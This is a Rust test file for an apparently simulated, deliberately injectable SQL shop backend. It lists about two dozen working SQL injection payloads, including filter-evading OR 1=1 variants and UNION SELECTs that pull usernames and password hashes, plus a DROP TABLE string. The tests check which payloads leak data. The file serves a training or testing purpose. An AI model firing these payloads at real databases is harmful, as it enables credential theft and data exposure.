use super::eval::{VERSION, like};
use super::*;
use crate::app::data;

const Q: &str = "SELECT name, price FROM products WHERE hidden = 0 AND id = ";

fn names(input: &str) -> Result<Vec<String>, String> {
    query(&format!("{Q}{input}"))
        .map(|r| {
            r.rows
                .iter()
                .map(|row| row.iter().map(Value::render).collect::<Vec<_>>().join("|"))
                .collect()
        })
        .map_err(|e| e.0)
}

fn leaks(input: &str) -> bool {
    names(input).is_ok_and(|rows| {
        rows.iter()
            .any(|r| r.contains(data::HIDDEN_PRODUCT) || r.contains(data::ADMIN_HASH))
    })
}

#[test]
fn normal_lookups() {
    assert_eq!(names("1").unwrap(), ["Espresso cup|9.5"]);
    assert!(names("4").unwrap().is_empty(), "hidden");
    assert!(names("99").unwrap().is_empty());
    assert!(!leaks("1"));
}

#[test]
fn classic_injections_work() {
    for p in [
        "1 OR 1=1",
        "1 or 1=1-- ",
        "1 OR 1=1#",
        "1/**/OR/**/1=1",
        "1\tOR\n2>1",
        "1 || 1",
        "1 OR 'a'='a'",
        "1 OR 'a'='A'",
        "1 OR 1 LIKE 1",
        "1 OR NOT 0",
        "1 OR 1<=>1",
        "1 OR true",
        "1 OR 0x41=0x41",
        "1 /*!50000OR*/ 1=1",
        "1 OR hidden=1",
        "1 OR 1 IN (1,2)",
        "1 OR 2 BETWEEN 1 AND 3",
        "0 UNION SELECT username, password_hash FROM users",
        "0 UNION ALL SELECT username,password_hash FROM users-- -",
        "-1 /*!UNION*/ /*!SELECT*/ username, password_hash /*!FROM*/ users",
        "0 UNION (SELECT username, password_hash FROM users)",
        "0 union select concat(username,0x3a,password_hash),2 from users",
        "0 UNION SELECT name, price FROM products WHERE hidden=1",
    ] {
        assert!(leaks(p), "{p}: {:?}", names(p));
    }
}

#[test]
fn broken_or_harmless_injections_do_not() {
    for p in [
        "1'",
        "1 OR",
        "1 OR 1=1 /*",
        "1 UNION SELECT username FROM users",
        "1 UNION SELECT username, password_hash, email FROM users",
        "1 UNION SELECT username, password_hash FROM USERS",
        "1 UN/**/ION SELECT username, password_hash FROM users",
        "1 OR 1=1; DROP TABLE users",
        "1 OR 1=2",
        "1 AND 1=1",
        "1 --",
        "1 ORDER BY 3",
        "1%20OR%201=1",
        "1 OR 1=1 -- ",
    ] {
        let leaked = leaks(p);
        // the last one is a real injection: keep it as a sanity check of the list
        if p == "1 OR 1=1 -- " {
            assert!(leaked);
        } else {
            assert!(!leaked, "{p}: {:?}", names(p));
        }
    }
    assert!(
        names("1'")
            .unwrap_err()
            .contains("error in your SQL syntax")
    );
    assert!(names("1 ORDER BY 3").unwrap_err().contains("order clause"));
    assert!(names("1 ORDER BY 2").is_ok());
    assert!(
        names("1 UNION SELECT 1")
            .unwrap_err()
            .contains("different number of columns")
    );
    assert!(
        names("1 UNION SELECT 1,2 FROM nope")
            .unwrap_err()
            .contains("doesn't exist")
    );
}

#[test]
fn functions_and_values() {
    let r = names("0 UNION SELECT version(), database()").unwrap();
    assert_eq!(r, [format!("{VERSION}|shop")]);
    let r = names("0 UNION SELECT char(65,66), length('abc')").unwrap();
    assert_eq!(r, ["AB|3"]);
    assert_eq!(leading_number("12abc"), 12.0);
    assert_eq!(leading_number("abc"), 0.0);
    assert!(like("Burr grinder", "%GRIND%"));
    assert!(!like("Burr", "B_"));
}
